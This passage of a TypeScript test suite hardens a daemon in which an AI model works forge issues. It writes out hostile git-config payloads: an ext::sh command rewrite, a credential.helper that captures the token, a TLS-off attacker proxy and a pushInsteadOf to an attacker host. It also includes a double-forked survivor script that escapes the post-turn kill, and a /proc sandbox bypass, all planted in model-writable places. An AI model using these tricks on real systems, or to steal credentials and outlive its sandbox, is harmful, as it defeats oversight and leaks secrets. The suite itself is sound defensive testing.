	const url = `${cfg.forgeUrl}/8gi-foundation/demo.git`;
	const env = pinnedEnv(forgeCallConfig(cfg, url));
	for (const target of [`file://${bare}`, `ext::sh -c touch% ${path.join(root, "pwned")}`]) {
		const planted = plantedGitDir([[`url.${target}.insteadOf`, url]]);
		const r = await gitAsync(["--git-dir", planted, "ls-remote", url], env);
		expect(r.code).not.toBe(0);
		expect(r.err).toContain("not allowed");
	}
	expect(fs.existsSync(path.join(root, "pwned"))).toBe(false);
});

test("the token is read from its file at each call: a rotated token is used at once", async () => {
	await listLabelledIssues(deps(() => {}));
	fs.writeFileSync(cfg.tokenFile, "rotated-token-9876543210\n", { mode: 0o600 });
	await listLabelledIssues(deps(() => {}));
	expect(calls.map((c) => c.auth)).toEqual([`token ${TOKEN}`, "token rotated-token-9876543210"]);
	fs.chmodSync(cfg.tokenFile, 0o640);
	await expect(listLabelledIssues(deps(() => {}))).rejects.toThrow("chmod 600");
});

// ── who may give a vessel work (8SO, PR 70) ───────────────────────────────

test("an issue by an author without write access is never worked", async () => {
	perms = { stranger: "read" };
	const i = issue(4, { user: { login: "stranger" } });
	store.set(4, i);
	const d = deps(() => {
		throw new Error("the model must not be reached");
	});
	expect(await workIssue(i, d)).toEqual({ kind: "skipped", why: "author has no write access" });
	expect(d.prompts).toEqual([]);
	expect(posts()).toEqual([]);
	expect(remoteRefs()).toEqual(["refs/heads/main"]);
	// Recorded, so it is not re-checked every tick; an edit by a writer re-opens it.
	expect(readWorkState(path.join(root, "data"))).toHaveProperty(["8gi-foundation/demo#4"]);
});

test("permission errors fail closed; a trusted login needs no forge answer", async () => {
	perms = {};
	expect(
		await authorMayWrite(
			deps(() => {}),
			"8gi-foundation/demo",
			"podjamz",
		),
	).toBe(false);
	cfg.trustedAuthors = ["podjamz"];
	expect(
		await authorMayWrite(
			deps(() => {}),
			"8gi-foundation/demo",
			"PodJamz",
		),
	).toBe(true);
	perms = { podjamz: "admin", r: "read", o: "owner" };
	cfg.trustedAuthors = [];
	const d = deps(() => {});
	expect(await authorMayWrite(d, "8gi-foundation/demo", "podjamz")).toBe(true);
	expect(await authorMayWrite(d, "8gi-foundation/demo", "o")).toBe(true);
	expect(await authorMayWrite(d, "8gi-foundation/demo", "r")).toBe(false);
	expect(await authorMayWrite(d, "8gi-foundation/demo", "../admin")).toBe(false);
});

test("re-checked when the turn starts: the fresh issue is what the model reads", async () => {
	// Picked as labelled; by the turn the label is gone.
	store.set(4, issue(4, { labels: [] }));
	expect(
		await workIssue(
			issue(4),
			deps(() => {}),
		),
	).toEqual({ kind: "skipped", why: "label removed" });
	// The author no longer matches what was picked.
	store.set(5, issue(5, { user: { login: "someone-else" } }));
	expect(
		await workIssue(
			issue(5),
			deps(() => {}),
		),
	).toEqual({ kind: "skipped", why: "author changed" });
	// Write access revoked after the pick.
	perms = {};
	expect(
		await workIssue(
			issue(6),
			deps(() => {}),
		),
	).toEqual({
		kind: "skipped",
		why: "author has no write access",
	});
	// An edited body: the model reads the body as it is now, not as listed.
	perms = { podjamz: "write" };
	store.set(7, issue(7, { body: "THE CURRENT BODY" }));
	const d = deps(() => "ok");
	await workIssue(issue(7, { body: "the listed body" }), d);
	expect(d.prompts[0]).toContain("THE CURRENT BODY");
	expect(d.prompts[0]).not.toContain("the listed body");
});

test("an existing branch is never moved, not even by a fast-forward", async () => {
	sh(root, "--git-dir", remote, "branch", "8to/4", "main");
	const before = sh(root, "--git-dir", remote, "rev-parse", "8to/4");
	const out = await workIssue(
		issue(4),
		deps((dir) => fs.appendFileSync(path.join(dir, "README.md"), "x\n")),
	);
	expect(out).toEqual({ kind: "comment", why: "push rejected" });
	expect(sh(root, "--git-dir", remote, "rev-parse", "8to/4")).toBe(before);
	expect(calls.some((c) => c.url.endsWith("/pulls"))).toBe(false);
});

test("a capped turn leaves the issue unanswered so it is picked again tomorrow", async () => {
	const d = deps(() => {});
	d.runTurn = async () => ({ status: "capped", reason: "cap reached" });
	expect(await workIssue(issue(4), d)).toEqual({ kind: "capped", reason: "cap reached" });
	expect(readWorkState(path.join(root, "data"))).toEqual({});
	expect(posts()).toEqual([]);
});

test("a failed turn posts nothing and is tried again", async () => {
	const d = deps(() => {});
	d.runTurn = async () => ({ status: "error", reason: "no model call was recorded" });
	expect((await workIssue(issue(4), d)).kind).toBe("error");
	expect(readWorkState(path.join(root, "data"))).toEqual({});
	expect(posts()).toEqual([]);
	expect(remoteRefs()).toEqual(["refs/heads/main"]);
});

test("a tick works the oldest labelled issue once, then is quiet", async () => {
	const list = [issue(8), issue(3), issue(1, { labels: [{ name: "vessel:8so" }] })];
	const d = deps(() => "answered", list);
	expect(await vesselWorkTick(d)).toEqual({ kind: "comment", why: "no change" });
	expect(d.prompts).toHaveLength(1);
	expect(d.prompts[0]).toContain("8gi-foundation/demo#3");
	await vesselWorkTick(d);
	expect(d.prompts[1]).toContain("8gi-foundation/demo#8");
	expect(await vesselWorkTick(d)).toBeNull();
	expect(d.prompts).toHaveLength(2);
});

// ── 8GO ruling on PR 71: token-carrying git never reads config the model could write ──
//
// Every repro from 8SO's two reads, planted in every model-writable place, plus a live
// survivor: a setsid, double-forked process that escapes the post-turn kill and writes
// the hostile config into every git dir it can reach under <data>/. On macOS it runs
// under the real run_command seatbelt profile; where no sandbox can be applied (a build machine
// has no bwrap) it skips <data>/keys/ itself, which is what the sandbox enforces.

const REAL_GIT = execFileSync("sh", ["-c", "command -v git"], { encoding: "utf8" }).trim();

/** A smart-HTTP forge (git http-backend) that wants Basic vessel:<TOKEN> and records every Authorization. */
function httpForge(projectRoot: string) {
	const seen: string[] = [];
	let plantedHeader = 0;
	const server = Bun.serve({
		port: 0,
		hostname: "127.0.0.1",
		async fetch(req) {
			// Every payload sets http.extraHeader: a request carrying it read planted config.
			if (req.headers.get("x-planted")) plantedHeader++;
			const auth = req.headers.get("authorization");
			if (auth) seen.push(auth);
			if (auth !== basic(TOKEN))
				return new Response("auth", {
					status: 401,
					headers: { "www-authenticate": 'Basic realm="forge"' },
				});
			const u = new URL(req.url);
			const body = new Uint8Array(await req.arrayBuffer());
			const p = Bun.spawn([REAL_GIT, "http-backend"], {
				env: {
					PATH: process.env.PATH ?? "",
					GIT_PROJECT_ROOT: projectRoot,
					GIT_HTTP_EXPORT_ALL: "1",
					GIT_CONFIG_NOSYSTEM: "1",
					GIT_CONFIG_GLOBAL: "/dev/null",
					REMOTE_USER: "vessel",
					REMOTE_ADDR: "127.0.0.1",
					REQUEST_METHOD: req.method,
					PATH_INFO: u.pathname,
					QUERY_STRING: u.search.slice(1),
					CONTENT_TYPE: req.headers.get("content-type") ?? "",
					CONTENT_LENGTH: String(body.length),
					HTTP_CONTENT_ENCODING: req.headers.get("content-encoding") ?? "",
					GIT_PROTOCOL: req.headers.get("git-protocol") ?? "",
				},
				stdin: body,
				stdout: "pipe",
				stderr: "ignore",
			});
			const out = Buffer.from(await new Response(p.stdout).arrayBuffer());
			await p.exited;
			let cut = out.indexOf("\r\n\r\n");
			let skip = 4;
			if (cut < 0) {
				cut = out.indexOf("\n\n");
				skip = 2;
			}
			const headers = new Headers();
			let status = 200;
			for (const line of out.subarray(0, cut).toString().split(/\r?\n/)) {
				const i = line.indexOf(":");
				if (i < 0) continue;
				const k = line.slice(0, i).trim();
				const v = line.slice(i + 1).trim();
				if (k.toLowerCase() === "status") status = Number.parseInt(v, 10);
				else headers.append(k, v);
			}
			return new Response(out.subarray(cut + skip), { status, headers });
		},
	});
	return {
		url: `http://127.0.0.1:${server.port}`,
		seen,
		plantedHits: () => plantedHeader,
		stop: () => server.stop(true),
	};
}

/**
 * A prefix that runs a command under run_command's OS sandbox for this data dir, if one applies here.
 * On Linux the survivor below runs under the mount-only bwrap args (the same binds and keys/ tmpfs,
 * no PID namespace): under the full args a process cannot outlive its command (#72, #120, proved by
 * the test after 8GO 7), so the mount-only set is the strongest survivor a host can still produce,
 * one whose bwrap has no PID namespace.
 */
function sandboxPrefix(dataDir: string): string[] | null {
	const p = {
		roots: [realpathLoose(dataDir)],
		files: [],
		dirs: [realpathLoose(path.join(dataDir, "keys"))],
	};
	if (process.platform === "darwin") return ["sandbox-exec", "-p", buildRunCommandProfile(p)];
	try {
		execFileSync("bwrap", ["--dev-bind", "/", "/", "true"], { stdio: "ignore" });
		return ["bwrap", ...buildBwrapArgs(p, false)];
	} catch {
		return null;
	}
}

type Kind = "read1-cred" | "read1-transport" | "read2-ext" | "unpinned" | "all";

interface World {
	forge: ReturnType<typeof httpForge>;
	attacker: ReturnType<typeof authRecorder>;
	proxyHits: () => number;
	marker: string;
	loot: string;
	gitLog: string;
	plantedLog: string;
	payload: string;
	sandboxed: boolean;
	survivorPid: number | null;
	startSurvivor: () => Promise<void>;
	plantInTurn: (tree: string, gitfileForm?: boolean) => void;
	stop: () => void;
}

/** The hostile world of both reads: an HTTP forge, an attacker host, an attacker proxy, payloads, a survivor. */
function hostileWorld(kind: Kind): World {
	const dataDir = path.join(root, "data");
	const forge = httpForge(root);
	const attacker = authRecorder();
	let proxied = 0;
	const proxy = Bun.serve({
		port: 0,
		hostname: "127.0.0.1",
		fetch() {
			proxied++;
			return new Response("no", { status: 502 });
		},
	});
	const cloneUrl = `${forge.url}/remote.git`;
	const marker = path.join(root, "MARKER");
	const loot = path.join(root, "loot.txt");
	const parts: Record<Exclude<Kind, "all">, string> = {
		// Read 1: a generic helper; on `store` git hands it the password.
		"read1-cred": `[credential]\n\thelper = "!f() { touch ${marker}; cat >> ${loot}; }; f"\n`,
		// Read 1: per-URL TLS off and a proxy, more specific than the per-host pins.
		"read1-transport": `[http "${cloneUrl}"]\n\tsslVerify = false\n\tproxy = http://127.0.0.1:${proxy.port}\n`,
		// Read 2: ext allowed by its own key, and the forge URL rewritten to a command.
		"read2-ext": `[protocol "ext"]\n\tallow = always\n[url "ext::sh -c touch% ${marker}"]\n\tinsteadOf = ${cloneUrl}\n`,
		// Keys no pin covers: an include, a CA file, a push rewrite to the attacker.
		unpinned: "",
	};
	const included = path.join(root, "attacker.gitconfig");
	fs.writeFileSync(included, parts["read2-ext"] + parts["read1-cred"]);
	parts.unpinned = `[include]\n\tpath = ${included}\n[http "${forge.url}"]\n\tsslCAInfo = ${path.join(root, "attacker-ca.pem")}\n[url "${attacker.url}/"]\n\tpushInsteadOf = ${forge.url}/\n`;
	const body = kind === "all" ? Object.values(parts).join("") : parts[kind];
	const payload = path.join(root, "payload.gitconfig");
	fs.writeFileSync(payload, `# vessel-planted\n[http]\n\textraHeader = X-Planted: yes\n${body}`);

	// Calls are logged and slowed so the survivor gets a window before each one.
	const bin = path.join(root, "bin-hostile");
	const gitLog = path.join(root, "git-hostile.log");
	fs.mkdirSync(bin, { recursive: true });
	fs.writeFileSync(
		path.join(bin, "git"),
		`#!/bin/sh
sleep 0.1
forge=no; env | grep -q '^GIT_CONFIG_KEY_[0-9]*=credential\\..*\\.helper$' && forge=yes
printf '%s\\t%s\\t%s\\t%s\\t%s\\n' "$forge" "$PWD" "$HOME" "$GIT_INDEX_FILE" "$*" >> ${gitLog}
exec ${REAL_GIT} "$@"
`,
		{ mode: 0o755 },
	);
	const savedPath = process.env.PATH;
	process.env.PATH = `${bin}:${savedPath}`;

	const plantedLog = path.join(root, "planted.log");
	fs.writeFileSync(plantedLog, "");
	const prefix = sandboxPrefix(dataDir);
	const pidFile = path.join(root, "survivor.pid");
	const script = path.join(root, "survivor.sh");
	const keysPrune = prefix ? "" : `-path ${path.join(dataDir, "keys")} -prune -o`;
	fs.writeFileSync(
		script,
		`#!/bin/sh
echo $$ > ${pidFile}
n=0
while [ $n -lt 1500 ]; do
  n=$((n+1))
  grep -q vessel-planted ${dataDir}/.gitconfig 2>/dev/null || cat ${payload} >> ${dataDir}/.gitconfig 2>/dev/null
  find ${dataDir} ${keysPrune} -type d -print 2>/dev/null | while IFS= read -r d; do
    if [ -f "$d/HEAD" ] && ! grep -q vessel-planted "$d/config" 2>/dev/null; then
      cat ${payload} >> "$d/config" 2>/dev/null && echo "$d" >> ${plantedLog}
    fi
  done
  sleep 0.02
done
`,
	);
	const world: World = {
		forge,
		attacker,
		proxyHits: () => proxied,
		marker,
		loot,
		gitLog,
		plantedLog,
		payload,
		sandboxed: prefix !== null,
		survivorPid: null,
		async startSurvivor() {
			const argv = [
				...(prefix ?? []),
				"perl",
				"-MPOSIX",
				"-e",
				'exit 0 if fork; POSIX::setsid(); exit 0 if fork; POSIX::setpgid(0, 0); chdir "/"; exec @ARGV or die',
				"sh",
				script,
			];
			execFileSync(argv[0] as string, argv.slice(1), { stdio: "ignore" });
			// `echo $$ > file` creates the file before it writes the pid, so existence alone can read ""
			// (Number("") is 0). Wait, bounded, for a real pid.
			for (let i = 0; i < 250 && !world.survivorPid; i++) {
				const pid = fs.existsSync(pidFile) ? Number(fs.readFileSync(pidFile, "utf8").trim()) : 0;
				if (pid > 1) world.survivorPid = pid;
				else await Bun.sleep(20);
			}
		},
		plantInTurn(tree, gitfileForm = false) {
			// Every place the model can write: the tree's .git (dir or file form), old-style
			// pre-*/post-* git dirs beside the tree, <data>/.git, <data>/vessel-work/.git.
			const work = path.dirname(tree);
			const plant = (dir: string) => {
				fs.mkdirSync(path.join(dir, "objects"), { recursive: true });
				fs.mkdirSync(path.join(dir, "refs"), { recursive: true });
				fs.writeFileSync(path.join(dir, "HEAD"), "ref: refs/heads/main\n");
				fs.writeFileSync(path.join(dir, "config"), fs.readFileSync(payload));
				fs.appendFileSync(plantedLog, `${dir}\n`);
			};
			if (gitfileForm) {
				plant(path.join(work, "evil-git"));
				fs.writeFileSync(path.join(tree, ".git"), `gitdir: ${path.join(work, "evil-git")}\n`);
			} else plant(path.join(tree, ".git"));
			for (const d of ["pre-x/git", "post-x/git", "pre-y", "post-y"]) plant(path.join(work, d));
			plant(path.join(dataDir, ".git"));
			plant(path.join(dataDir, "vessel-work", ".git"));
			fs.writeFileSync(path.join(dataDir, ".gitconfig"), fs.readFileSync(payload));
		},
		stop() {
			process.env.PATH = savedPath;
			if (world.survivorPid)
				try {
					process.kill(-world.survivorPid, "SIGKILL");
				} catch {
					try {
						process.kill(world.survivorPid, "SIGKILL");
					} catch {}
				}
			forge.stop();
			attacker.stop();
			proxy.stop(true);
		},
	};
	cfg = { ...cfg, forgeUrl: forge.url };
	return world;
}

interface GitCall {
	forge: boolean;
	cwd: string;
	home: string;
	index: string;
	args: string[];
	sub: string;
	gitDir: string | null;
}

function gitCalls(log: string): GitCall[] {
	if (!fs.existsSync(log)) return [];
	return (
		fs
			.readFileSync(log, "utf8")
			.trim()
			.split("\n")
			// A commit message spans lines; its continuation lines are not calls.
			.filter((l) => l.split("\t").length >= 5)
			.map((l) => {
				const [forge, cwd, home, index, argv] = l.split("\t") as [
					string,
					string,
					string,
					string,
					string,
				];
				const args = argv.split(" ");
				const sub = args.find((a) => !a.startsWith("-")) ?? "";
				let gitDir: string | null = null;
				const gd = args.find((a) => a.startsWith("--git-dir="));
				if (gd) gitDir = gd.slice("--git-dir=".length);
				const sep = args.indexOf("--separate-git-dir");
				if (sep >= 0) gitDir = args[sep + 1] ?? null;
				if (sub === "clone" && args.includes("--bare")) gitDir = args.at(-1) ?? null;
				return { forge: forge === "yes", cwd, home, index, args, sub, gitDir };
			})
	);
}

const under = (p: string, top: string) => {
	const a = realpathLoose(p);
	const b = realpathLoose(top);
	return a === b || a.startsWith(b + path.sep);
};

/** Everything the ruling asserts after a hostile run. */
async function expectNothingReached(w: World, out: { kind: string }, n: number) {
	const deniedRoot = path.join(root, "data", "keys", "vessel-git");
	expect(out.kind).toBe("pr");
	// No marker: no planted helper, ext command or include ever ran.
	expect(fs.existsSync(w.marker)).toBe(false);
	expect(fs.existsSync(w.loot) ? fs.readFileSync(w.loot, "utf8") : "").not.toContain(TOKEN);
	// The token at the forge only: the attacker host and the attacker proxy saw nothing.
	expect(w.forge.seen).toContain(basic(TOKEN));
	// No forge request was shaped by planted config (each payload adds an extraHeader).
	expect(w.forge.plantedHits()).toBe(0);
	expect(w.attacker.hits()).toBe(0);
	expect(w.proxyHits()).toBe(0);
	// The push landed at the real forge.
	expect(
		execFileSync(REAL_GIT, ["--git-dir", remote, "rev-parse", "--verify", `refs/heads/8to/${n}`], {
			encoding: "utf8",
		}).trim(),
	).toMatch(/^[0-9a-f]{40}$/);
	// The hostile side did run, and no git dir it reached was used by a token-carrying call.
	const planted = new Set(
		fs
			.readFileSync(w.plantedLog, "utf8")
			.split("\n")
			.filter(Boolean)
			.map((p) => realpathLoose(p)),
	);
	expect(planted.size).toBeGreaterThan(0);
	const forgeCalls = gitCalls(w.gitLog).filter((c) => c.forge);
	expect(forgeCalls.map((c) => c.sub).sort()).toEqual(["clone", "clone", "ls-remote", "push"]);
	for (const c of forgeCalls) {
		if (c.gitDir) {
			expect(planted.has(realpathLoose(c.gitDir))).toBe(false);
			expect(under(c.gitDir, deniedRoot)).toBe(true);
		}
		expect(under(c.cwd, deniedRoot)).toBe(true);
		expect(under(c.home, deniedRoot)).toBe(true);
	}
	// Nothing is left behind in the denied root.
	expect(fs.readdirSync(deniedRoot)).toEqual([]);
}

async function hostileRun(
	kind: Kind,
	opts: { survivor: "during" | "before"; gitfileForm?: boolean },
) {
	const w = hostileWorld(kind);
	try {
		if (opts.survivor === "before") await w.startSurvivor();
		const d = deps(async (dir) => {
			w.plantInTurn(dir, opts.gitfileForm);
			if (opts.survivor === "during") await w.startSurvivor();
			fs.appendFileSync(path.join(dir, "README.md"), "x\n");
		});
		d.cloneUrl = () => `${w.forge.url}/remote.git`;
		const out = await workIssue(issue(4), d);
		await expectNothingReached(w, out, 4);
		return w;
	} finally {
		w.stop();
	}
}

test("8GO 1: read 1, a planted generic credential.helper never runs and never sees the token", async () => {
	await hostileRun("read1-cred", { survivor: "during" });
});

test("8GO 2: read 1, a planted http.<full repo url> sslVerify=false and proxy never take effect", async () => {
	await hostileRun("read1-transport", { survivor: "during" });
});

test("8GO 3: read 2, protocol.ext.allow plus insteadOf ext:: never runs, on clone, bare clone, ls-remote or push", async () => {
	await hostileRun("read2-ext", { survivor: "during" });
});

test("8GO 4: read 2 with the config protocol pins removed: GIT_ALLOW_PROTOCOL alone blocks it", async () => {
	const url = `${cfg.forgeUrl}/8gi-foundation/demo.git`;
	const marker = path.join(root, "MARKER4");
	const planted = plantedGitDir([
		["protocol.ext.allow", "always"],
		[`url.ext::sh -c touch% ${marker}.insteadOf`, url],
	]);
	const place = openGitPlace(cfg, url);
	const full = gitEnv(cfg, place, { forge: url });
	// The same env with every protocol.* pin taken out of GIT_CONFIG_*.
	const pairs: Array<[string, string]> = [];
	for (let i = 0; i < Number(full.GIT_CONFIG_COUNT); i++) {
		const k = full[`GIT_CONFIG_KEY_${i}`] as string;
		if (!k.startsWith("protocol.")) pairs.push([k, full[`GIT_CONFIG_VALUE_${i}`] as string]);
		delete full[`GIT_CONFIG_KEY_${i}`];
		delete full[`GIT_CONFIG_VALUE_${i}`];
	}
	full.GIT_CONFIG_COUNT = String(pairs.length);
	pairs.forEach(([k, v], i) => {
		full[`GIT_CONFIG_KEY_${i}`] = k;
		full[`GIT_CONFIG_VALUE_${i}`] = v;
	});
	expect(full.GIT_ALLOW_PROTOCOL).toBe("https");
	const r = await gitAsync(["--git-dir", planted, "ls-remote", url], full as NodeJS.ProcessEnv);
	expect(r.code).not.toBe(0);
	expect(r.err).toContain("not allowed");
	expect(fs.existsSync(marker)).toBe(false);
	// Control: without GIT_ALLOW_PROTOCOL too, the planted repro runs. The test is live.
	const bare = { ...full } as Record<string, string | undefined>;
	delete bare.GIT_ALLOW_PROTOCOL;
	await gitAsync(["--git-dir", planted, "ls-remote", url], bare as NodeJS.ProcessEnv);
	expect(fs.existsSync(marker)).toBe(true);
	fs.rmSync(place.dir, { recursive: true, force: true });
});

test("8GO 5: unpinned keys (include.path, http.<forge>.sslCAInfo, pushInsteadOf) never take effect; .git as a file", async () => {
	await hostileRun("unpinned", { survivor: "during", gitfileForm: true });
});

test("8GO 6: live survivor: a setsid process escapes the kill, plants read 1 and read 2 everywhere it can; the PR still opens clean", async () => {
	const w = await hostileRun("all", { survivor: "during" });
	// It escaped the kill: it was still alive when the run finished (stop() ends it).
	expect(w.survivorPid).toBeGreaterThan(1);
});

test("8GO 7: pre-turn survivor: one left from an earlier issue is running when the next clone starts", async () => {
	await hostileRun("all", { survivor: "before" });
});

const bwrapPidNamespace = (() => {
	if (process.platform !== "linux") return false;
	const args = buildBwrapArgs({ roots: [], files: [], dirs: [] });
	return spawnSync("bwrap", [...args, "true"], { stdio: "ignore" }).status === 0;
})();

test.if(bwrapPidNamespace)(
	"#72, #120: under the full bwrap args a setsid double fork does not outlive its command",
	async () => {
		const mark = path.join(root, "survived");
		const started = Date.now();
		const r = spawnSync(
			"bwrap",
			[
				...buildBwrapArgs({ roots: [], files: [], dirs: [] }),
				"perl",
				"-MPOSIX",
				"-e",
				'exit 0 if fork; POSIX::setsid(); exit 0 if fork; POSIX::setpgid(0, 0); chdir "/"; exec @ARGV or die',
				"sh",
				"-c",
				`sleep 1; echo up > ${mark}`,
			],
			{ stdio: ["ignore", "pipe", "pipe"], timeout: 10_000 },
		);
		expect(r.status).toBe(0);
		// The command's output closes when it exits, not when the survivor would have.
		expect(Date.now() - started).toBeLessThan(5_000);
		await Bun.sleep(1_500);
		expect(fs.existsSync(mark)).toBe(false);
	},
);

test("8GO 8: structure: forge calls use a git dir under the denied root or none; ls-remote none; cwd, HOME and index there too", async () => {
	const forge = httpForge(root);
	const bin = path.join(root, "bin-structure");
	const log = path.join(root, "git-structure.log");
	fs.mkdirSync(bin);
	fs.writeFileSync(
		path.join(bin, "git"),
		`#!/bin/sh
forge=no; env | grep -q '^GIT_CONFIG_KEY_[0-9]*=credential\\..*\\.helper$' && forge=yes
printf '%s\\t%s\\t%s\\t%s\\t%s\\n' "$forge" "$PWD" "$HOME" "$GIT_INDEX_FILE" "$*" >> ${log}
exec ${REAL_GIT} "$@"
`,
		{ mode: 0o755 },
	);
	const savedPath = process.env.PATH;
	process.env.PATH = `${bin}:${savedPath}`;
	cfg = { ...cfg, forgeUrl: forge.url };
	try {
		const d = deps((dir) => fs.appendFileSync(path.join(dir, "README.md"), "x\n"));
		d.cloneUrl = () => `${forge.url}/remote.git`;
		expect((await workIssue(issue(4), d)).kind).toBe("pr");
	} finally {
		process.env.PATH = savedPath;
		forge.stop();
	}
	const deniedRoot = path.join(root, "data", "keys", "vessel-git");
	const calls = gitCalls(log);
	for (const c of calls) {
		expect(under(c.cwd, deniedRoot)).toBe(true);
		expect(under(c.home, deniedRoot)).toBe(true);
		if (c.sub === "ls-remote") expect(c.gitDir).toBeNull();
		else expect(c.gitDir !== null && under(c.gitDir, deniedRoot)).toBe(true);
		if (c.index) expect(under(c.index, deniedRoot)).toBe(true);
	}
	expect(calls.filter((c) => c.forge).map((c) => c.sub)).toEqual([
		"clone",
		"clone",
		"ls-remote",
		"push",
	]);
	// The tokenless steps read the model's tree as work tree, with git dir and index denied.
	const add = calls.find((c) => c.sub === "add");
	expect(add?.args.some((a) => a.startsWith("--work-tree="))).toBe(true);
	expect(add?.index).not.toBe("");
	expect(forge.seen).toContain(basic(TOKEN));
});

test("8GO 9: boot refuses when the git root is not inside a dir the applied sandbox denies", async () => {
	const dataDir = path.join(root, "data");
	const env = { EIGHT_VESSEL_WORK: "1", VESSEL_CODE: "8to" };
	const lines: string[] = [];
	let started = 0;
	const boot = (deniedDirs: string[]) =>
		bootVesselWork({
			env,
			dataDir,
			hasCap: true,
			sandbox: { applied: true, mechanism: "seatbelt", deniedDirs, pidIsolated: true },
			uid: 1000,
			platform: "darwin",
			log: (l) => lines.push(l),
			start: () => {
				started++;
				return () => {};
			},
		});
	// The profile does not deny <data>/keys/: writable from the sandbox, so no start.
	expect(await boot([])).toBeNull();
	expect(await boot([path.join(dataDir, "secrets")])).toBeNull();
	expect(await boot([path.join(root, "elsewhere", "keys")])).toBeNull();
	expect(started).toBe(0);
	expect(lines).toHaveLength(3);
	expect(lines[0]).toContain("[vessel-work] not started:");
	expect(lines[0]).toContain("is not inside a dir the run_command sandbox denies");
	expect(await boot([path.join(dataDir, "keys")])).not.toBeNull();
	expect(started).toBe(1);
	// Against the real profile object: <data>/keys/ is denied only when <data> is a protected root.
	const saved = process.env.EIGHT_DATA_DIR;
	try {
		process.env.EIGHT_DATA_DIR = dataDir;
		const denied = protectedRunCommandPaths().dirs.filter((d) => path.basename(d) === "keys");
		expect(gitRootRefusal(vesselGitRoot(cfg), denied)).toBeNull();
		delete process.env.EIGHT_DATA_DIR;
		const other = protectedRunCommandPaths().dirs.filter((d) => path.basename(d) === "keys");
		expect(gitRootRefusal(vesselGitRoot(cfg), other)).toContain("is not inside");
	} finally {
		if (saved === undefined) delete process.env.EIGHT_DATA_DIR;
		else process.env.EIGHT_DATA_DIR = saved;
	}
});

// ── 8SO on PR 71 at 17469338: Linux /proc bypass and a root daemon ──

test("8SO: vessel work never starts as root, and on Linux never without bwrap's own PID namespace and /proc", async () => {
	const dataDir = path.join(root, "data");
	const deniedDirs = [path.join(dataDir, "keys")];
	const lines: string[] = [];
	let started = 0;
	const boot = (sandbox: SandboxStatus, uid: number, platform: NodeJS.Platform) =>
		bootVesselWork({
			env: { EIGHT_VESSEL_WORK: "1", VESSEL_CODE: "8to" },
			dataDir,
			hasCap: true,
			sandbox,
			uid,
			platform,
			log: (l) => lines.push(l),
			start: () => {
				started++;
				return () => {};
			},
		});
	const isolated = { applied: true as const, mechanism: "bwrap", deniedDirs, pidIsolated: true };
	// Root: a sandboxed command could replace /usr/bin/git or /bin/sh.
	expect(await boot(isolated, 0, "linux")).toBeNull();
	expect(await boot({ ...isolated, mechanism: "seatbelt" }, 0, "darwin")).toBeNull();
	expect(lines.at(-1)).toContain("runs as root (uid 0)");
	// Linux, bwrap without the PID namespace: /proc/<daemon pid>/root reaches keys/.
	const leaky = {
		...isolated,
		pidIsolated: false,
		isolationReason: "bwrap runs without --unshare-pid --proc /proc",
	};
	expect(await boot(leaky, 1000, "linux")).toBeNull();
	expect(lines.at(-1)).toContain("not in its own PID namespace with a fresh /proc");
	expect(lines.at(-1)).toContain("--unshare-pid");
	expect(await boot({ ...isolated, mechanism: "seatbelt" }, 1000, "linux")).toBeNull();
	expect(started).toBe(0);
	expect(await boot(isolated, 1000, "linux")).not.toBeNull();
	expect(await boot({ ...isolated, mechanism: "seatbelt" }, 1000, "darwin")).not.toBeNull();
	expect(started).toBe(2);
});

test("8SO: the PID isolation probe wants --unshare-pid --proc /proc and catches a /proc/<pid>/root read", () => {
	const keys = path.join(root, "data", "keys");
	const args = buildBwrapArgs({ roots: [], files: [], dirs: [keys] });
	const run = (argv: string[]) =>
		(Bun.spawnSync(argv, { stdout: "ignore", stderr: "ignore" }).exitCode ?? 1) as number;
	const noWrap = (bin: string, a: string[]) => [bin, ...a];
	// The args: each flag is required.
	expect(bwrapPidIsolation(["--dev-bind", "/", "/"], [keys], run, noWrap)).toContain(
		"--unshare-pid",
	);
	expect(
		bwrapPidIsolation(
			args.filter((a) => a !== "--unshare-pid"),
			[keys],
			run,
			noWrap,
		),
	).toContain("--unshare-pid");
	const seen: string[][] = [];
	expect(
		bwrapPidIsolation(
			args,
			[keys],
			(argv) => {
				seen.push(argv);
				// The control opens; the canary does not.
				return argv.join(" ").includes(".proc-control") ? 0 : 1;
			},
			noWrap,
			4242,
		),
	).toBeNull();
	expect(seen[0]?.join(" ")).toContain(`/proc/self/root${path.dirname(keys)}/.proc-control-4242`);
	expect(seen[1]?.join(" ")).toContain(`/proc/4242/root${keys}/.proc-canary-4242`);
	expect(fs.readdirSync(keys).filter((f) => f.startsWith(".proc-canary"))).toEqual([]);
	if (process.platform !== "linux") return;
	// Linux, live: unwrapped, the canary opens through /proc/<pid>/root (8SO's bypass) and
	// the probe refuses.
	expect(bwrapPidIsolation(args, [keys], run, noWrap)).toContain("through /proc/");
	// With a PID namespace and a fresh /proc (util-linux unshare standing in for bwrap,
	// which no Linux host here has), the same read fails and the probe passes.
	const unshare = (bin: string, a: string[]) => [
		"unshare",
		...(process.getuid?.() === 0 ? [] : ["--user", "--map-root-user"]),
		"--pid",
		"--fork",
		"--mount-proc",
		bin,
		...a,
	];
	if (run(unshare("true", [])) !== 0) return;
	expect(bwrapPidIsolation(args, [keys], run, unshare)).toBeNull();
});

// The image file stays on our forge, so a public copy of this tree does not have it.
const ourImage = path.join(import.meta.dir, "..", "..", "infra", "hetzner", "Dockerfile");
test.skipIf(!fs.existsSync(ourImage))("8SO: the daemon image (infra/hetzner/Dockerfile) runs as a non-root user", () => {
	const file = ourImage;
	const lines = fs.readFileSync(file, "utf8").split("\n");
	const lastFrom = lines.findLastIndex((l) => /^FROM\s/i.test(l));
	const users = lines
		.slice(lastFrom)
		.filter((l) => /^USER\s/i.test(l))
		.map((l) => l.replace(/^USER\s+/i, "").trim());
	expect(users.length).toBeGreaterThan(0);
	const user = users.at(-1) as string;
	expect(["root", "0", "0:0", "root:root"]).not.toContain(user);
	// The daemon's data dir is that user's, so it can run there at all.
	expect(lines.some((l) => l.includes(`chown -R ${user}:${user} /var/lib/8gent`))).toBe(true);
});

// ── 8SO after PR 71 merged: a positive control, and no lost bwrap on a mount-only host ──

test("8SO: a wrapper that cannot run anything never passes the /proc probe (positive control)", () => {
	const keys = path.join(root, "data", "keys");
	const args = buildBwrapArgs({ roots: [], files: [], dirs: [keys] });
	// The daemon's own runner: spawnSync's status, 1 when it could not start.
	const run = (argv: string[]) =>
		spawnSync(argv[0] as string, argv.slice(1), { stdio: "ignore" }).status ?? 1;
	// Every command fails, so the canary read "fails" too: that alone must not pass.
	expect(
		bwrapPidIsolation(
			args,
